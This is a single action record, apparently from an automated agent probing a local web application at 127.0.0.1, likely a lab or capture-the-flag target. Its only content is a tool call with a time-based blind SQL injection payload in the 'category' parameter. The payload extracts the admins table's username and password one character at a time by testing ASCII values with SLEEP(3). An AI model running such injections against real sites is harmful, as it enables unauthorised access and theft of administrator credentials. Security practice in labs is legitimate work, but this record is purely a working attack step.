# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则第8字符确认为b(98), 否则需重新评估","directly_call_identifier":"sqli_time_blind_char8_confirm_b","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),8,1))=98,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"next_movements":[]}
```

